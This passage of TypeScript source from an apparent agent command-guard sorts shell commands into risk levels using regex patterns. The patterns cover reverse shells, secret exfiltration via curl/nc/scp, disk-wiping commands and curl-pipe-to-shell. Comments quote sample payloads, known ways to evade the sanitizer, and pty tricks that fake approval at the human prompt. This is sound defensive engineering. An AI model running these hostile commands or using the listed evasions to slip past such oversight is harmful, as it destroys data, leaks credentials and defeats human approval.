/**
 * Centralized risk assessment rules.
 * Single source of truth — imported by command-interceptor, audit-logger, and config-defaults.
 *
 * Risk patterns are matched against a *sanitized* view of the command line
 * (see `sanitizeCommandForMatching`), not the raw string: quoted text that a
 * command consumes as DATA (a commit message, a PR body, an `echo` argument)
 * must not be mistaken for a command, while quoted text that a shell or eval
 * wrapper EXECUTES (`bash -c "…"`, `eval "…"`) must still be scanned.
 */

export type CommandRiskLevel = "low" | "medium" | "high" | "critical";

/** Directories where `rm -rf /<dir>` is catastrophic (data loss / unbootable). */
const CRITICAL_DIRS = "home|etc|usr|boot|root|sys|proc|lib|lib64|bin|sbin|opt";

/**
 * Catastrophic, irreversible commands. These are hard-blocked unconditionally —
 * no policy, mode, or deny-list can opt out of them. Kept as pattern *sources*
 * so the default policy deny-list (`DEFAULT_BLOCKED_PATTERNS`) is exactly this
 * set, byte for byte, and can never drift from it.
 */
/**
 * Reverse shells — an interactive shell handed to an attacker over a socket.
 * In an agent-security product these must never rate low/allowed (sable-0ki7:
 * evaluate_command rated them low). Folded into CRITICAL so they are hard-
 * blocked with no policy opt-out, exactly like the other catastrophes.
 *
 * Each source is matched against the *sanitized, lowercased* command (see
 * assessCommandRisk), so quoted prose and an eval's `-c`/`-e` argument are
 * already inlined — `echo /dev/tcp` is redacted to `echo`, while
 * `python3 -c '…pty.spawn("/bin/sh")'` exposes its payload. Every signature is
 * deliberately narrow: each was checked against benign look-alikes that share a
 * keyword (`nc -z`, OpenBSD `nc -C host 25`, `socat - TCP:h:p`,
 * `systemctl … docker.socket`, `node … --socket-path … --shell /bin/bash`,
 * `strace -e trace=socket /bin/sh`, `ls config/dev/tcp/`,
 * `import socket; print(...)`) with no false positive — see
 * risk-rules-reverse-shell.test.ts.
 *
 * Known static-analysis limits. These fail OPEN (rate low) because the payload
 * is unreadable after sanitization, not because a pattern is loose; they are
 * tracked for a follow-up (sable-czo1 sibling), not papered over with a broad
 * rule that would also hard-block benign commands:
 *   - a payload piped into a non-shell interpreter — `echo '<code>' | python3` —
 *     whose stdin the sanitizer redacts (the broadest gap);
 *   - a payload split across shell variables (`a=/dev/tc;b=p/…`) or hidden in an
 *     unreadable `$(…)`/base64 blob;
 *   - the quoted-operand forms of `php -r`, `gawk /inet/`, `telnet`, and the
 *     non-standard `rcat`. (socat's quoted `EXEC:`/`SYSTEM:` program is read:
 *     socat is code-carrying, sable-gmgh.)
 * `… | sh` and base64-into-shell still degrade to high via shellProgramFromStream.
 */
const REVERSE_SHELL_PATTERN_SOURCES: string[] = [
  // bash/zsh net redirect `>& /dev/tcp/host/port`: output to the socket or fd
  // duplication onto it (`>`, `>&`, `&>`, `<>`, `<&`), or a shell reading its
  // program from it (`bash < /dev/tcp/…`; `-c` excluded so the inlined
  // payload is not mistaken for the shell's stdin). A read-only redirect —
  // the wait-for-port idiom `bash -c '</dev/tcp/h/p'`, `cat < /dev/tcp/…` —
  // and a path component (`ls config/dev/tcp/`) do not match.
  `((>|<>|[<>]&)\\s*|\\b(ba|z|da|k|a)?sh(\\s+-[abd-z]+)*\\s*<\\s*)/dev/(tcp|udp)/`,
  // …or an interactive shell anywhere beside the pseudo-device.
  `^(?=[\\s\\S]*(^|[\\s<>&;|])/dev/(tcp|udp)/)(?=[\\s\\S]*\\b(ba|z|da|k|a)?sh\\s+-[a-z]*i)`,
  // netcat with an exec flag: `-e` anywhere in a short-flag cluster (`-e`,
  // `-ve`, `-nve`) or the long `--exec`/`--sh-exec`/`--lua-exec`. `-c` is
  // intentionally omitted — after lowercasing it is indistinguishable from
  // OpenBSD `nc -C` (CRLF), and no benign nc cluster carries `e`. Plain
  // `nc -z`/`-l`/`-v`/`-nv` do not match.
  `\\b(nc|ncat|netcat)\\b[^|;&]*\\s(-[a-z]*e\\b|--(sh-|lua-)?exec\\b)`,
  // named-pipe relay `mkfifo /tmp/f; … nc …; … /bin/sh`. Requires a fifo AND a
  // netcat AND a shell (any order), so a fifo beside a benign `nc -z`/`nc -l`
  // health check does not match.
  `^(?=[\\s\\S]*\\b(mkfifo|mknod)\\b)(?=[\\s\\S]*\\b(nc|ncat|netcat)\\b)(?=[\\s\\S]*(/bin/(ba)?sh|\\b(ba)?sh\\b[^\\n]*-i))`,
  // socat with a program endpoint `EXEC:`/`SYSTEM:`. A plain relay
  // (`socat - TCP:host:port`) has neither and does not match.
  `\\bsocat\\b[\\s\\S]*\\b(exec|system):`,
  // interpreter socket one-liner, part A: a socket *call* (not the bare word,
  // which is in `--socket-path`/`docker.socket`/`trace=socket`) together with a
  // spawn that NAMES a shell. Order-independent anchored lookaheads — so a
  // payload that opens the socket after the spawn (the canonical Node.js form)
  // is still caught — and linear (no `prefix[\\s\\S]*suffix` backtracking).
  `^(?=[\\s\\S]*(socket\\.socket|\\bsocket\\s*\\(|tcpsocket\\.|io::socket|pf_inet|sock_stream|net\\.socket))(?=[\\s\\S]*(pty\\.spawn|/bin/(ba)?sh|(os\\.system|system|exec|popen|spawnsync|spawn|subprocess\\.(call|run|popen|check_output|check_call))\\s*[\\s(\\[{"']*/?(bin/)?(ba|z|da|a|k)?sh\\b))`,
  // interpreter socket one-liner, part B: a socket call + a generic exec/system
  // + socket-fd wiring (dup2/fileno/pipe/redirect/read-loop). Catches the forms
  // whose shell name arrives from the socket at runtime (perl `system $_ while
  // <$s>`, a node `.pipe()` bridge), without hard-blocking a benign socket
  // script that merely shells out (which has no such wiring).
  `^(?=[\\s\\S]*(socket\\.socket|\\bsocket\\s*\\(|tcpsocket\\.|io::socket|pf_inet|sock_stream|net\\.socket))(?=[\\s\\S]*(\\bexec\\b|\\bsystem\\b|os\\.system|subprocess\\.|\\bpopen\\s*\\(|\\bspawn\\s*\\())(?=[\\s\\S]*(dup2|fileno|\\.pipe\\s*\\(|<&|>&|fdopen|while\\s*<))`,
  // zsh TCP-module reverse shell (`zmodload zsh/net/tcp; ztcp host port; …`).
  `\\bzmodload\\b[\\s\\S]*zsh/net/tcp`,
  // powershell/pwsh TCPClient reverse shell (cross-platform pwsh on Linux too).
  `system\\.net\\.sockets\\.tcpclient`,
];

// Where a path ends in the shell: whitespace, end of input, or a token end
// (`;` `&` `|` `)` `<` `>` or a backtick). `rm -rf /;` is still `rm -rf /`
// (sable-5adm). Shared with python/rafter_cli/core/risk_rules.py.
const PATH_END = "([\\s;&|)<>`]|$)";

/**
 * Wrappers that run their argument as the command: `sudo -E mkfs …`,
 * `timeout 5 fdisk …`, `sh -c "mkfs …"`. Trailing flags and a bare numeric
 * argument (timeout's duration, nice's level) are consumed so the tool name is
 * still the next token.
 */
const COMMAND_WRAPPERS =
  "sudo|doas|env|command|time|exec|nohup|nice|ionice|timeout|stdbuf|strace|watch|xargs|sh|bash|zsh|dash|ash|ksh";

/**
 * The disk-tool pattern looks for a command start before the tool, and that
 * search grows with the square of the line on long runs of short statements.
 * It can only match where a disk tool is named, so it first checks that once,
 * from the start of the text, and a long line without one is rejected in
 * linear time.
 */
const DISK_TOOL_NAMED = String.raw`^(?=[\s\S]*(?:mkfs|fdisk|parted))[\s\S]*?`;

/**
 * Start of a command: the beginning of the line, just after a shell operator or
 * a `then`/`do`/`else` keyword, or just after one of the wrappers above.
 * Leading VAR=value assignments and an absolute path (`/sbin/mkfs.ext4`) are
 * allowed between that point and the tool name.
 *
 * Disk tools are catastrophic when INVOKED, not when named. Bare `mkfs`,
 * `fdisk` and `parted` substrings hard-blocked `vim departed.md` (sable-7dfe).
 * Each alternative is here because a real invocation escaped without it.
 */
const COMMAND_POSITION =
  `(?:^|[\\n;&|(\`][^\\S\\n]*|\\b(?:${COMMAND_WRAPPERS})\\s+(?:-\\S+\\s+|\\d+\\s+)*|\\b(?:then|do|else)\\s+)` +
  `(?:\\w+=\\S*[^\\S\\n]+)*(?:[\\w.-]*/)*`;

/**
 * Partition/filesystem tools that destroy a disk. `mkfs.<fs>` covers the
 * ext4/xfs/btrfs spellings; `s?fdisk` covers both fdisk and sfdisk.
 */
const DISK_TOOLS = `(?:mkfs(?:\\.[a-z0-9]+)?|s?fdisk|parted)`;

const CRITICAL_PATTERN_SOURCES: string[] = [
  // rm -rf / (root only, any flag order). `/*` is the root's every entry, so it
  // is the same catastrophe as `/` (sable-e7ju).
  `rm\\s+(-[a-z]*r[a-z]*\\s+)*-[a-z]*f[a-z]*\\s+/\\*?${PATH_END}`,
  `rm\\s+(-[a-z]*f[a-z]*\\s+)*-[a-z]*r[a-z]*\\s+/\\*?${PATH_END}`,
  // rm -rf on critical top-level directories
  `rm\\s+(-[a-z]*r[a-z]*\\s+)*-[a-z]*f[a-z]*\\s+/(${CRITICAL_DIRS})(/|${PATH_END})`,
  `rm\\s+(-[a-z]*f[a-z]*\\s+)*-[a-z]*r[a-z]*\\s+/(${CRITICAL_DIRS})(/|${PATH_END})`,
  `:\\s*\\(\\s*\\)\\s*\\{\\s*:\\s*\\|\\s*:\\s*&\\s*\\}\\s*;\\s*:`,   // fork bomb
  `\\bdd\\b[^|;&]{0,300}\\bof=/dev/(?:sd|nvme|vd|xvd|hd|mmcblk|disk|md\\d|dm-|mapper/)`,
  `>\\s*/dev/(?:sd|nvme|vd|xvd|hd|mmcblk|disk|md\\d|dm-|mapper/)`,
  `${DISK_TOOL_NAMED}${COMMAND_POSITION}${DISK_TOOLS}${PATH_END}`,
  ...REVERSE_SHELL_PATTERN_SOURCES,
];

export const CRITICAL_PATTERNS: RegExp[] = CRITICAL_PATTERN_SOURCES.map((s) => new RegExp(s));

// sable-07ld: a secret read and sent off the machine in one command (the payload
// of a prompt injection), and the catastrophic infrastructure deletes. Approval,
// not a hard block: a source alone (cat ~/.ssh/id_rsa) or a sink alone (curl -d
// with literal data) stays low. Kept byte-identical with risk_rules.py.
const EXFIL_SOURCE = String.raw`(?:(?:~|\$home|\$\{home\}|/home/[^/\s]+|/root|/users/[^/\s]+)/\.(?:ssh(?:/(?![\w.-]*\.pub\b)|(?=[\s'\"|;&)]|$))|aws/|gnupg|config/gh/|config/gcloud/|kube/config|docker/config\.json|netrc|npmrc|pypirc|git-credentials)|(?:^|[\s/=@'\"])\.env(?!\.(?:example|sample|template|dist)\b)(?:\.[\w-]+)?(?=$|[\s'\"|;&)])|\bprintenv\b|(?:^|[|;&(]\s*)env\s*\||\bgh\s+auth\s+token\b|\baws\s+configure\s+export-credentials\b|\bgcloud\s+auth\s+print-access-token\b)`;
const EXFIL_SINK = String.raw`(?:\b(?:nc|ncat|netcat|socat|telnet)\b|\bcurl\b[^|;&]{0,300}\s(?:-d|--data(?:-binary|-raw|-urlencode)?|--form|-t|--upload-file)(?:[\s=]|$)|\bcurl\b[^|;&]{0,300}\s-f\s*['\"]?[\w.-]*=@|\bwget\b[^|;&]{0,300}--post-(?:data|file)|\b(?:scp|rsync)\b[^|;&]{0,300}\s[\w.-]*@?[\w.-]+:|\|\s*ssh\b)`;

/** A secret source and a network sink in one command (sable-07ld). */
export const EXFIL_PATTERN = new RegExp(`^(?=[\\s\\S]*${EXFIL_SOURCE})(?=[\\s\\S]*${EXFIL_SINK})`);

export const HIGH_PATTERNS: RegExp[] = [
  EXFIL_PATTERN,
  /\b(?:terraform|tofu)\s+(?:-\S+\s+)*destroy\b/,
  /\b(?:terraform|tofu)\s+apply\b[^|;&]{0,300}\s-destroy\b/,
  /\bkubectl\s+delete\s+(?:-\S+\s+)*(?:ns|namespaces?)(?:[\s/]|$)/,
  /\bkubectl\s+delete\b[^|;&]{0,300}\s--all\b/,
  /\baws\s+s3\s+rb\b/,
  /\baws\s+s3\s+rm\b[^|;&]{0,300}--recursive\b/,
  /\bgcloud\s+projects\s+delete\b/,
  /\baz\s+group\s+delete\b/,
  // sable-lbyp: a pseudo-terminal wrapper around rafter's own approval prompt.
  // `rafter agent exec` grants approval only to a person at a TTY; `script`,
  // `expect`, `unbuffer`, `socat` and Python's pty module manufacture one and
  // can type "yes". Wrapping rafter in any of them is itself the signal.
  /\b(?:script|expect|unbuffer|socat)\b.*\brafter(?:-cli)?\s+agent\s+exec\b/,
  // Scoped to `agent exec` exactly as the sibling above is. Without the
  // subcommand this matched ANY rafter invocation wrapped in Python's pty
  // module -- `rafter --version`, `rafter audit`, `rafter secrets scan` all
  // went low -> high. That contradicts this patch's own principle that only
  // `agent exec` carries a command, and in headless CI a HIGH with stdin not
  // a TTY is DENIED outright (exit 1), turning a previously-succeeding call
  // into a hard failure.
  /\bpty\.(?:spawn|fork|openpty)\b.*\brafter(?:-cli)?['",\s]+agent['",\s]+exec\b/,
  /rm\s+(-[a-z]*r[a-z]*\s+)*-[a-z]*f[a-z]*/,  // rm -rf, -fr, -r -f, -f -r (any path)
  /rm\s+(-[a-z]*f[a-z]*\s+)*-[a-z]*r[a-z]*/,  // rm -fr, reversed
  /sudo\s+rm/,
  /\bchmod\b[^|;&]{0,200}?\s(?:0?777|[ug]*[oa][ugoa]*\+rwx)(?=\s|$)/,
  /^(?=[\s\S]*\b(?:curl|wget)\b)(?=[\s\S]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:bash|sh|zsh|dash|ksh)\b)/,
  // sable-mktm: an interpreter run on the download, not given it as data.
  /^(?=[\s\S]*\b(?:curl|wget)\b)(?=[\s\S]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:python[\d.]*|perl|node|ruby|php)(?:\s+-)?\s*(?:$|[|;&)]))/,
  /wget.*\|\s*(bash|sh|zsh|dash)\b/,
  /git\s+push\b.*\s--force\b/,                           // --force anywhere after push
  /git\s+push\b.*\s-[a-zA-Z]*f\b/,                      // -f or combined flags like -vf
  /git\s+push\b.*\s--force-(with-lease|if-includes)\b/,  // specific force variants
  /git\s+push\s+\S*\s+\+/,                               // refspec force: git push origin +main
  /docker\s+system\s+prune/,
  /npm\s+publish/,
  /pypi.*upload/,
];

export const MEDIUM_PATTERNS: RegExp[] = [
  /sudo/,
  /chmod/,
  /chown/,
  /systemctl/,
  /service/,
  /\bkill\s+(?:-9|-(?:sig)?kill|-s\s+(?:sig)?kill|--signal[=\s]+(?:sig)?kill)\b/,
  /pkill/,
  /killall/,
];

/**
 * Default policy deny-list. Identical to the built-in unconditional hard-block
 * set: a deny-list entry hard-denies, so the *defaults* must never match a
 * merely approval-grade command. (The old literals — e.g. the substring
 * "rm -rf /" — hard-denied `rm -rf /tmp/build`, which is HIGH and belongs in
 * DEFAULT_REQUIRE_APPROVAL, not in a deny-list.)
 */
export const DEFAULT_BLOCKED_PATTERNS: string[] = [...CRITICAL_PATTERN_SOURCES];

export const DEFAULT_REQUIRE_APPROVAL: string[] = [
  "rm -rf",
  "sudo rm",
  "^(?=[\\s\\S]*\\bcurl\\b)(?=[\\s\\S]*\\|\\s*(bash|sh|zsh|dash)\\b)",
  "^(?=[\\s\\S]*\\bwget\\b)(?=[\\s\\S]*\\|\\s*(bash|sh|zsh|dash)\\b)",
  "chmod 777",
  "git push --force",
  "git push -f",
  "git push --force-with-lease",
  "git push --force-if-includes",
  "git push .* \\+",
];

// ---------------------------------------------------------------------------
// Argument-aware command sanitizer
// ---------------------------------------------------------------------------
//
// The risk patterns above describe *shell commands*. Matching them against the
// raw command line treats quoted argument text as if it were a command, so
//
//     gh pr create --body "…don't git push --force…"
//     git commit -m "don't git push --force"
//
// were flagged as force-pushes. Simply ignoring quoted text is NOT a fix: a
// shell or eval wrapper *executes* its quoted argument, so `bash -c "rm -rf /"`
// must still hard-block. The sanitizer is therefore argument-aware:
//
//   * tokenize respecting quotes, escapes, command substitution and redirects;
//   * split on chain operators (`;` `&&` `||` `|` `&`), keeping them in place so
//     pipeline rules (`curl … | bash`) still match;
//   * a shell's `-c` argument IS a command → recursively sanitize and inline it;
//   * `$(…)` / backticks (outside single quotes) ARE commands → same;
//   * arguments a command consumes as text (`echo`/`grep` operands, `-m`,
//     `--body`, …) and prose-shaped quoted arguments are DATA → redacted;
//   * everything else is preserved byte for byte.
//
// Known limitation: an *unrecognized* evaluator that takes a bare quoted command
// string with no `-c`/`-e`-style flag (e.g. a bespoke `myrunner "rm -rf /"`) has
// its argument treated as data. Anything reached through a real shell, an eval
// flag, a substitution, or an unquoted argument is still scanned.

/** Shells whose `-c` argument is a command string to execute. */
const SHELL_EXECS = new Set(["bash", "sh", "zsh", "dash", "ksh", "ash", "fish", "su"]);

/** Execs whose arguments are executable text (a remote command, a script). */
const EVAL_EXECS = new Set([
  // `trap 'cmd' EXIT` registers a command string that runs when the shell
  // LEAVES. The payload is an ordinary quoted operand, so without this it is
  // redacted as prose exactly as `echo "..."` correctly is. The deferral
  // changes the deny message and the audit trail, not the decision. (rf-zvll A2)
  "trap",
  "eval",
  "exec",
  "ssh",
  "sshpass",
  "xargs",
]);

/**
 * Programs that run text, as the command word. Spelling one with quotes or a
 * backslash (`e'v'al`, `"bash"`, `\eval`) changes nothing for the shell, so
 * it only serves to hide the word from a reader.
 */
const QUOTED_RUNNERS = new Set(["eval", "source", ".", "bash", "sh", "zsh", "dash", "ksh", "ash", "fish", "su"]);
/** Of those, the ones that run nothing without an argument (`'.'||` in SQL). */
const RUNNERS_NEEDING_AN_ARGUMENT = new Set(["eval", "source", "."]);

/**
 * True if a command word from QUOTED_RUNNERS is quoted or escaped. A data
 * heredoc body is left out: a quoted `'.'` on a line of SQL is not a command.
 */
function namesQuotedRunner(s: string): boolean {
  const { pieces, unterminated } = tokenize(stripHeredocBodies(s));
  if (unterminated) return false;
  let seg: Piece[] = [];
  const check = () => {
    const exec = resolveExecPiece(seg);
    if (exec === null || !(exec.quoted || exec.escaped === true)) return false;
    const name = execName(exec.text);
    if (!QUOTED_RUNNERS.has(name)) return false;
    return !RUNNERS_NEEDING_AN_ARGUMENT.has(name) || seg.slice(seg.indexOf(exec) + 1).some((p) => p.op === null);
  };
  for (const p of pieces) {
    if (p.op !== null && CHAIN_OPS.has(p.op)) {
      if (check()) return true;
      seg = [];
      continue;
    }
    seg.push(p);
  }
  return check();
}

/** Flags carrying an executable string (`bash -c`, `python -c`, `mysql -e`, `find -exec`). */
const EVAL_FLAGS = new Set(["-c", "-e", "--command", "--execute", "--eval", "-exec", "--exec"]);

/** Prefix wrappers that delegate to the command that follows them. */
const TAIL_WRAPPERS = new Set([
  "sudo", "doas", "env", "nohup", "timeout", "nice", "ionice",
  "time", "watch", "setsid", "stdbuf", "chrt", "command",
  "unbuffer",  // expect's pty wrapper: delegates to the command that follows (sable-lbyp)
]);

/** Commands whose operands are pure text data — searching or printing, never executing. */
const TEXT_EXECS = new Set(["echo", "printf", "grep", "egrep", "fgrep", "rg", "ag", "ack"]);

/** Flags whose value is human prose (a message, a body, a title) — never a command. */
const TEXT_FLAGS = new Set([
  "-m", "--message", "--body", "--body-text", "--title", "--description",
  "--reason", "--notes", "--subject", "--comment", "--annotation",
]);

/** Operators that chain independent commands. */
const CHAIN_OPS = new Set([";", "&&", "||", "|", "&"]);

/** Operators whose following token is a redirect target (a path — never data). */
// `<<<` is deliberately ABSENT: it is a here-STRING, and its operand is stdin
// CONTENT, not a path. Treating it as a redirect target left the text
// untouched, which over-blocked a data owner (`cat <<< "…rm -rf /…" > notes.md`
// classified critical — #230's shape, one operator over) and under-blocked a
// shell one (`bash <<< "rm -rf /"` classified high, though the shell runs it).
// Falling through to the ordinary operand path asks the question the heredoc
// work already answers: does this command execute what it reads? (sable-4nt2)
const REDIRECT_OPS = new Set([">", ">>", "<", "<<"]);

/** Bound on recursion through nested shell wrappers / substitutions. */
const MAX_SANITIZE_DEPTH = 8;

interface Piece {
  /** Span in the source string. */
  start: number;
  end: number;
  /** Operator text, or null for a word. */
  op: string | null;
  /** Unquoted, unescaped word content (empty for operators). */
  text: string;
  /** Whether any part of the word was quoted. */
  quoted: boolean;
  /**
   * Whether an unquoted backslash escaped a character in the word. The shell
   * removes it — `r\m` and `\rm` run `rm` (sable-e7ju) — so `text` is what
   * runs while the source span still holds the backslash.
   */
  escaped?: boolean;
  /** Contents of any command substitutions that the shell would execute. */
  substs: string[];
}

function isOpChar(c: string): boolean {
  // \n and \r are statement separators (rf-6pqx): a newline ends a command
  // exactly as ";" does, so a payload on a later line is classified on its own.
  return c === ";" || c === "&" || c === "|" || c === ">" || c === "<" || c === "\n" || c === "\r";
}

/** Read a `$(…)` substitution starting at `i`; returns its contents and the next index. */
function readSubst(s: string, i: number): { inner: string; next: number } {
  let j = i + 2;
  let depth = 1;
  let inner = "";
  while (j < s.length && depth > 0) {
    const ch = s[j];
    if (ch === "(") depth++;
    else if (ch === ")") {
      depth--;
      if (depth === 0) { j++; break; }
    }
    inner += ch;
    j++;
  }
  return { inner, next: j };
}

/** Read a backtick substitution starting at `i`. */
function readBacktick(s: string, i: number): { inner: string; next: number } {
  let j = i + 1;
  let inner = "";
  while (j < s.length && s[j] !== "`") { inner += s[j]; j++; }
  return { inner, next: Math.min(j + 1, s.length) };
}

/**
 * Split a command line into words and operators, respecting quotes and substitutions.
 * `unterminated` is set when a quote is never closed — the parse is then unreliable
 * and the caller must FAIL CLOSED (match the raw string) rather than trust a
 * desynchronized sanitization (se-y6vo: `$'a\'b'` swallows a trailing payload).
 */
function tokenize(s: string): { pieces: Piece[]; unterminated: boolean } {
  const pieces: Piece[] = [];
  let unterminated = false;
  let i = 0;

  while (i < s.length) {
    const c = s[i];

    // Whitespace EXCEPT newlines is skipped; a newline falls through to the
    // operator branch below so it becomes a statement separator (rf-6pqx).
    if (/\s/.test(c) && c !== "\n" && c !== "\r") { i++; continue; }

    // `<(cmd)` / `>(cmd)` — PROCESS SUBSTITUTION. The content is a command that
    // RUNS, exactly as `$(cmd)` does, so it goes in substs and the existing
    // recursive scan handles it with no new rule.
    //
    // Without this the tokenizer never forms the construct: it emits op `<`,
    // which is in REDIRECT_OPS, so `(cmd` becomes a redirect TARGET and is left
    // untouched, while the remaining words are redacted as the host's data
    // operands. TWO independent wrong decisions that conspire —
    // `ack <(rm -rf /)` sanitized to `ack <(rm    `, harmless-looking head
    // preserved and dangerous tail deleted. Fixing either alone leaves the
    // bypass, which is worth knowing when reviewing this. (rf-zvll)
    if ((c === "<" || c === ">") && s[i + 1] === "(") {
      const start = i;
      const r = readSubst(s, i);
      i = r.next;
      pieces.push({ start, end: i, op: null, text: "", quoted: false, substs: [r.inner] });
      continue;
    }

    if (isOpChar(c)) {
      const start = i;
      if (c === "\n" || c === "\r") {
        // Normalize a line break (incl. CRLF) to a ";" separator piece.
        i += 1;
        pieces.push({ start, end: i, op: ";", text: ";", quoted: false, substs: [] });
        continue;
      }
      const two = s.slice(i, i + 2);
      // `<<<` before `<<`, or it tokenizes as `<<` + `<` and the here-string
      // operand becomes a redirect target — left untouched, which is how it
      // ended up both over- and under-blocked (sable-4nt2).
      const three = s.slice(i, i + 3);
      const op =
        three === "<<<"
          ? three
          : (two === "&&" || two === "||" || two === ">>" || two === "<<")
            ? two
            : c;
      i += op.length;
      pieces.push({ start, end: i, op, text: op, quoted: false, substs: [] });
      continue;
    }

    const start = i;
    let text = "";
    let quoted = false;
    let escaped = false;
    const substs: string[] = [];

    while (i < s.length) {
      const ch = s[i];
      if (/\s/.test(ch) || isOpChar(ch)) break;

      if (ch === "\\") {
        // Line continuation: `\` immediately before a newline (incl. CRLF) is
        // deleted by the shell — `r\<NL>m` is `rm`, so the newline must not be
        // absorbed into the word (rf-6pqx/se-y6vo).
        const nxt = s[i + 1] ?? "";
        if (nxt === "\n") { i += 2; continue; }
        if (nxt === "\r") { i += 2; if (s[i] === "\n") i++; continue; }
        i++;
        escaped = true;
        if (i < s.length) { text += s[i]; i++; }
        continue;
      }

      // Single quotes are inert: no expansion, no substitution.
      if (ch === "'") {
        i++;
        quoted = true;
        let closed = false;
        while (i < s.length) {
          if (s[i] === "'") { closed = true; i++; break; }
          text += s[i]; i++;
        }
        if (!closed) unterminated = true;
        continue;
      }

      // Double quotes are data, but `$( )` / backticks inside them DO execute.
      if (ch === '"') {
        i++;
        quoted = true;
        let closed = false;
        while (i < s.length) {
          if (s[i] === '"') { closed = true; i++; break; }
          if (s[i] === "\\") {
            const nxt = s[i + 1] ?? "";
            if (nxt === "\n") { i += 2; continue; }
            if (nxt === "\r") { i += 2; if (s[i] === "\n") i++; continue; }
            i++;
            if (i < s.length) { text += s[i]; i++; }
            continue;
          }
          if (s[i] === "$" && s[i + 1] === "(") {
            const r = readSubst(s, i); substs.push(r.inner); i = r.next; continue;
          }
          if (s[i] === "`") {
            const r = readBacktick(s, i); substs.push(r.inner); i = r.next; continue;
          }
          text += s[i];
          i++;
        }
        if (!closed) unterminated = true;
        continue;
      }

      if (ch === "$" && s[i + 1] === "(") {
        const r = readSubst(s, i); substs.push(r.inner); i = r.next; continue;
      }
      if (ch === "`") {
        const r = readBacktick(s, i); substs.push(r.inner); i = r.next; continue;
      }

      text += ch;
      i++;
    }

    pieces.push({ start, end: i, op: null, text, quoted, escaped, substs });
  }

  return { pieces, unterminated };
}

/** `/usr/bin/rm` → `rm`; used to classify the executable of a segment. */
function execName(text: string): string {
  const base = text.slice(text.lastIndexOf("/") + 1);
  return base.toLowerCase();
}

const ENV_ASSIGNMENT = /^[A-Za-z_][A-Za-z0-9_]*=/;
const SHELL_C_FLAG = /^-[a-z]*c$/;
const LONG_FLAG_WITH_VALUE = /^(--[a-z][a-z-]*)=/;
const NUMERIC_ARG = /^\d+[a-z]*$/i;

/**
 * A heredoc introducer: `<<`, optional `-`/`~` (indented-terminator forms), an
 * optional quote around the delimiter, and the delimiter word. Group 1 is the
 * dash/tilde, group 3 is the delimiter name. `g` so we can find all on a line.
 */
const HEREDOC_START = /(?<!<)<<(?!<)([-~]?)\s*(['"]?)([A-Za-z_][A-Za-z0-9_]*)\2/g;
/** Chain/pipe operators, used to find the statement that owns a heredoc. */
const CHAIN_SPLIT = /\|\||&&|[;|&]/;

interface Replacement { start: number; end: number; with: string; }

/**
 * Decide, for one segment (a single command in a chain), which spans are DATA
 * and which are code, appending the resulting replacements.
 */
/**
 * The effective executable of a segment (`sudo rm -rf /` -> `rm`), used to ask
 * what the NEXT stage of a pipeline does with this stage's output.
 */
function segmentExec(pieces: Piece[]): string {
  const isRedirectTarget = new Array<boolean>(pieces.length).fill(false);
  for (let i = 1; i < pieces.length; i++) {
    const prev = pieces[i - 1];
    if (prev.op && REDIRECT_OPS.has(prev.op) && !pieces[i].op) isRedirectTarget[i] = true;
  }
  for (let i = 0; i < pieces.length; i++) {
    const p = pieces[i];
    if (p.op || isRedirectTarget[i]) continue;
    if (!p.quoted && ENV_ASSIGNMENT.test(p.text)) continue;
    if (!p.quoted && TAIL_WRAPPERS.has(execName(p.text))) {
      let j = i + 1;
      while (j < pieces.length) {
        const q = pieces[j];
        if (q.op || isRedirectTarget[j]) { j++; continue; }
        if (q.text.startsWith("-") || /^\d+[a-z]*$/i.test(q.text)) { j++; continue; }
        break;
      }
      i = j - 1;
      continue;
    }
    return execName(p.text);
  }
  return "";
}

function processSegment(
  pieces: Piece[],
  depth: number,
  out: Replacement[],
  pipedIntoShell = false,
  outputExecuted = false
): void {
  // A word is a redirect target when the piece before it is `>`/`>>`/`<`.
  const isRedirectTarget = new Array<boolean>(pieces.length).fill(false);
  for (let i = 1; i < pieces.length; i++) {
    const prev = pieces[i - 1];
    if (prev.op && REDIRECT_OPS.has(prev.op) && !pieces[i].op) isRedirectTarget[i] = true;
  }

  // Effective executable: skip env assignments and prefix wrappers (`sudo`,
  // `env`, `timeout 5`, `nice -n 15`, …) to reach the command they delegate to.
  let execIdx = -1;
  for (let i = 0; i < pieces.length; i++) {
    const p = pieces[i];
    if (p.op || isRedirectTarget[i]) continue;
    if (!p.quoted && ENV_ASSIGNMENT.test(p.text)) continue;
    if (execIdx === -1 && !p.quoted && TAIL_WRAPPERS.has(execName(p.text))) {
      // Skip the wrapper's own flags and their numeric/duration values.
      let j = i + 1;
      while (j < pieces.length) {
        const q = pieces[j];
        if (q.op || isRedirectTarget[j]) { j++; continue; }
        if (q.text.startsWith("-") || /^\d+[a-z]*$/i.test(q.text)) { j++; continue; }
        break;
      }
      i = j - 1;
      continue;
    }
    execIdx = i;
    break;
  }

  const exec = execIdx === -1 ? "" : execName(pieces[execIdx].text);
  const isTextExec = TEXT_EXECS.has(exec);

  // A segment is code-carrying when some part of it is a command string the
  // segment will execute: a shell, an eval-style flag, or an eval-style exec.
  // Its quoted arguments are NOT prose and must stay visible to the patterns.
  let hasShellExec = false;
  let hasEvalFlag = false;
  for (let i = 0; i < pieces.length; i++) {
    const p = pieces[i];
    if (p.op || isRedirectTarget[i]) continue;
    if (!p.quoted && SHELL_EXECS.has(execName(p.text))) hasShellExec = true;
    if (!p.quoted && EVAL_FLAGS.has(p.text.toLowerCase())) hasEvalFlag = true;
  }
  // sable-lbyp: rafter's own `agent exec` runs its operand, so the hook must
  // see through its own binary the way it sees through `bash -c`.
  // sable-gmgh: socat's EXEC:/SYSTEM: addresses run a program, so a quoted one
  // (`EXEC:"bash -li",pty`) is a command, not prose.
  const codeCarrying =
    hasShellExec || hasEvalFlag || EVAL_EXECS.has(exec) || exec === "socat" ||
    rafterExecRunsOperand(pieces, execIdx);

  // sable-c6an. Two questions the code conflated, and conflating them gets one
  // of them wrong:
  //   codeCarrying   — this segment RUNS a command string it was handed
  //   executesOutput — this segment's STDOUT becomes code somewhere else
  //                    (`… | bash`, or a substitution used as a -c script)
  // `bash -c "echo 'rm -rf /'"` is the first and not the second, so its operand
  // stays data; `bash -c "$(echo rm -rf /)"` is the second, so it is code.
  const executesOutput = pipedIntoShell || outputExecuted;

  let seenShell = false;
  let pendingScript = false;
  let prevTextFlag = false;

  for (let i = 0; i < pieces.length; i++) {
    const p = pieces[i];
    if (p.op) { prevTextFlag = false; continue; }

    const isExecTok = i === execIdx;
    const flagName = p.text.toLowerCase();

